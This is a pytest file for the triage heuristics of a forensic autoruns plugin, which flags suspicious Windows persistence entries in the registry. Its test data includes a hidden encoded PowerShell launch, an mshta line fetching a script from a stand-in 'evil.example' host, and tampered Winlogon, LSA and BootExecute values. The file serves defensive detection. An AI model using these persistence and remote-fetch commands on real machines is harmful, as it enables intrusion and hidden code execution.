"""Unit tests for the pure-Python triage heuristics (no memory image needed).

Run:  python -m pytest tests/ -q     (volatility3 must be importable)
"""
import importlib.util
import pathlib

spec = importlib.util.spec_from_file_location(
    "autoruns", pathlib.Path(__file__).resolve().parents[1] / "plugins" / "autoruns.py")
ar = importlib.util.module_from_spec(spec)
spec.loader.exec_module(ar)


def f(cat, name, data, extra=""):
    return ar.assess(cat, name, data, extra)


def test_benign_run_entry():
    assert f("Run", "ctfmon", r"C:\WINDOWS\system32\ctfmon.exe") == []
    assert ar.score([]) == "INFO"


def test_temp_path_and_script():
    assert "TEMP_PATH" in f("Run", "x", r"C:\Documents and Settings\u\Local Settings\Temp\a.exe")
    fl = f("Run", "x", r"wscript.exe C:\Users\Public\a.vbs")
    assert "TEMP_PATH+SCRIPT" in fl and ar.score(fl) == "HIGH"


def test_encoded_powershell_and_url():
    fl = f("Run", "u", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==")
    assert "ENCODED" in fl and ar.score(fl) == "HIGH"
    assert "URL" in f("RunOnce", "u", "mshta http://evil.example/a.hta")


def test_winlogon_tamper():
    assert f("Winlogon", "Shell", "explorer.exe") == []
    assert f("Winlogon", "Shell", "explorer.exe, evil.exe") == ["WINLOGON_TAMPER"]
    assert f("Winlogon", "Userinit", r"C:\WINDOWS\system32\userinit.exe,") == []
    assert "WINLOGON_TAMPER" in f("Winlogon", "Userinit", r"C:\WINDOWS\system32\userinit.exe,C:\x\bad.exe")


def test_appinit_ifeo_silentexit():
    assert "APPINIT" in f("AppInit_DLLs", "AppInit_DLLs", r"C:\x\hook.dll")
    assert f("AppInit_DLLs", "AppInit_DLLs", "") == []
    assert "IFEO_DEBUGGER" in f("IFEO-Debugger", "Debugger", r"C:\Windows\System32\cmd.exe")
    assert f("IFEO-Debugger", "Debugger", "vsjitdebugger.exe") == []
    assert "SILENTEXIT" in f("SilentProcessExit", "MonitorProcess", "c:\\x.exe")


def test_lsa_and_bootexecute():
    assert f("LSA", "Authentication Packages", "msv1_0") == []
    assert "LSA_UNKNOWN" in f("LSA", "Authentication Packages", "msv1_0\nmimilib")
    assert f("BootExecute", "BootExecute", "autocheck autochk *") == []
    assert "BOOTEXEC_TAMPER" in f("BootExecute", "BootExecute", "autocheck autochk *\nevil")


def test_masquerade_and_double_ext():
    assert "MASQUERADE" in f("Run", "x", r"C:\Users\a\svchost.exe")
    assert f("Run", "x", r"C:\WINDOWS\system32\svchost.exe -k netsvcs") == []
    assert "DOUBLE_EXT" in f("Run", "x", r"C:\data\invoice.pdf.exe")


def test_unquoted_service_path():
    assert "UNQUOTED_PATH" in f("Service", "svc", r"C:\Program Files\Some App\svc.exe -x")
    assert f("Service", "svc", r'"C:\Program Files\Some App\svc.exe" -x') == []


def test_exe_hijack():
    assert f("ExeHijack", "(Default)", '"%1" %*') == []
    assert "EXE_HIJACK" in f("ExeHijack", "(Default)", r"C:\x\wrap.exe ""%1"" %*")


def test_first_executable():
    assert ar.first_executable('"C:\\a b\\c.exe" -x') == "C:\\a b\\c.exe"
    assert ar.first_executable(r"C:\x\y.exe /s") == r"C:\x\y.exe"
